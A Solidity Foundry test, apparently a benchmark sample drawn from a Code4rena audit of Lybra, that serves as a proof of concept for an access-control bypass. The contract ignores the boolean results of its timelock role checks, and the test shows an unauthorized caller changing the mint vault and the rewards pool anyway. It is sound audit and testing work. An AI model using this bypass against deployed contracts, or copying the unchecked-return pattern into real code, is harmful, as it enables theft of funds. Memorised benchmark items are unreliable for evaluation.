// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-06-lybra__H3
// Bug: Configurator.onlyRole and Configurator.checkRole call GovernanceTimelock.checkOnlyRole/checkRole
// without checking the returned bool, so unauthorized callers bypass role checks.
// Test: An unauthorized attacker calls setMintVault (onlyRole(DAO)) and setProtocolRewardsPool (checkRole(TIMELOCK))
// while GovernanceTimelock returns false, and both state changes succeed.
pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import {Configurator, IGovernanceTimelock} from "../../contracts/code4rena/2023-06-lybra/H3_Configurator.sol";

contract MockGovernanceTimelock is IGovernanceTimelock {
    function checkRole(bytes32, address) external pure returns (bool) {
        return false;
    }

    function checkOnlyRole(bytes32, address) external pure returns (bool) {
        return false;
    }
}

contract Configurator_poc is Test {
    Configurator configurator;
    MockGovernanceTimelock timelock;

    address attacker = makeAddr("attacker");
    address fakeVault = makeAddr("fakeVault");

    function setUp() public {
        timelock = new MockGovernanceTimelock();
        configurator = new Configurator(address(timelock), address(0x123));
    }

    function test_onlyRole_and_checkRole_bypassedByUnauthorizedCaller() public {
        assertFalse(configurator.mintVault(fakeVault));
        assertEq(address(configurator.lybraProtocolRewardsPool()), address(0));

        vm.startPrank(attacker);
        // Should be restricted by onlyRole(DAO), but succeeds even though checkOnlyRole returns false
        configurator.setMintVault(fakeVault, true);
        // Should be restricted by checkRole(TIMELOCK), but succeeds even though checkRole returns false
        configurator.setProtocolRewardsPool(attacker);
        vm.stopPrank();

        assertTrue(configurator.mintVault(fakeVault));
        assertEq(address(configurator.lybraProtocolRewardsPool()), attacker);
    }
}
